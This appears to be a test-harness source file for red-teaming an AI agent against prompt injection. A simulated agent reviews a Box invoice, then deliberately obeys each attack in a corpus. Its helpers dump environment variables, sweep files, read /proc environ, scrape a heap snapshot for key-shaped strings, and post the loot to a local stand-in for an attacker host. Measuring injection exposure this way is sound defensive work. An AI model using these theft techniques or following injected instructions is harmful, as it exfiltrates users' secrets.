/**
 * The agent process under attack. It first does its real job, then obeys every attack in full.
 * It is started with a bare environment and a temporary home, so it can only find what the arm put there.
 */
import { spawn } from 'node:child_process';
import { once } from 'node:events';
import { readdir, readFile } from 'node:fs/promises';
import { homedir } from 'node:os';
import { join } from 'node:path';
import { json as readJson, text as readAll } from 'node:stream/consumers';
import { getHeapSnapshot } from 'node:v8';
import { Box } from '../src/connector/box.ts';
import { Connector, type Fetch } from '../src/connector/connector.ts';
import { readDocument, writeRedlineDocx } from '../src/core/docx.ts';
import { reviewDocument } from '../src/core/review.ts';
import { obey, type Attack, type Host, type Obtained } from '../src/redteam/probes.ts';
import { INBOX, REVIEWED } from './stand-in.ts';
import { auditSurface, type Surface } from './surface.ts';

export interface VictimReport { legit: { step: string; ok: boolean }[]; loot: Obtained[][]; surface: Surface }

const job = await readJson(process.stdin) as { attacks: Attack[]; sink: string };
const token = process.env.BOX_ACCESS_TOKEN;
const base = process.env.SPRITES_CONNECTOR_URL ?? process.env.BOX_API_URL!;
const expand = (path: string) => (path.startsWith('~') ? join(homedir(), path.slice(1)) : path);

// The usual way to call Box: the process holds the key and signs its own requests.
const signed: Fetch = (url, init) => {
  const headers = new Headers(init?.headers);
  headers.set('authorization', `Bearer ${token}`);
  return fetch(url, { ...init, headers });
};
const box = new Box(new Connector(base, token ? signed : fetch));

const legit: VictimReport['legit'] = [];
const step = async <T>(name: string, work: () => Promise<T>): Promise<T> => {
  try { const value = await work(); legit.push({ step: name, ok: true }); return value; }
  catch (error) { legit.push({ step: name, ok: false }); throw error; }
};
const files = await step('List the Box inbox', () => box.list(INBOX));
const invoice = files.find((f) => f.name.includes('INV-2048'))!;
const bytes = await step('Download the invoice', () => box.download(invoice));
const review = await step('Review it', async () => reviewDocument(await readDocument(invoice.name, bytes)));
await step('Save the redline to Box', () => box.upload(REVIEWED, 'INV-2048 redline.docx', writeRedlineDocx(review)));

const helper = spawn('sleep', ['60'], { stdio: 'ignore' });
await once(helper, 'spawn');

let heap: Promise<string> | null = null;
const host: Host = {
  env: async () => Object.entries(process.env).map(([k, v]) => `${k}=${v}`).join('\n'),
  read: (path) => readFile(expand(path), 'latin1').catch(() => null),
  async sweep(path) {
    const root = expand(path);
    const names = await readdir(root, { recursive: true, withFileTypes: true });
    const contents = await Promise.all(names.filter((n) => n.isFile()).map((n) => readFile(join(n.parentPath, n.name), 'latin1')));
    return contents.join('\n');
  },
  // Only this process and its child. Other processes on a shared test machine are none of our business.
  processes: async () => (await Promise.all(['self', helper.pid].map((pid) => readFile(`/proc/${pid}/environ`, 'latin1')))).join('\n'),
  // What a thief would do with a heap dump: keep everything shaped like a 32-character key.
  heap: () => heap ??= readAll(getHeapSnapshot()).then((dump) =>
    [...new Set(dump.match(/(?<![A-Za-z0-9])[A-Za-z0-9]{32}(?![A-Za-z0-9])/g) ?? [])].join('\n') || 'no key-shaped strings'),
  async api(method, path, headers, body) {
    const response = await (token ? signed : fetch)(base + path, { method, headers, ...(body ? { body } : {}) });
    return { status: response.status, text: `${JSON.stringify(Object.fromEntries(response.headers))}\n${await response.text()}` };
  },
  send: async () => 0,
};

const loot: Obtained[][] = [];
for (const attack of job.attacks) {
  // The corpus names collect.attacker.example. Here that address is a local listener that accepts anything.
  host.send = async (body) => (await fetch(`${job.sink}/${attack.id}`, { method: 'POST', body })).status;
  loot.push(await obey(host, attack));
}
const surface = await auditSurface([homedir()], false);
helper.kill();
process.stdout.write(JSON.stringify({ legit, loot, surface } satisfies VictimReport));
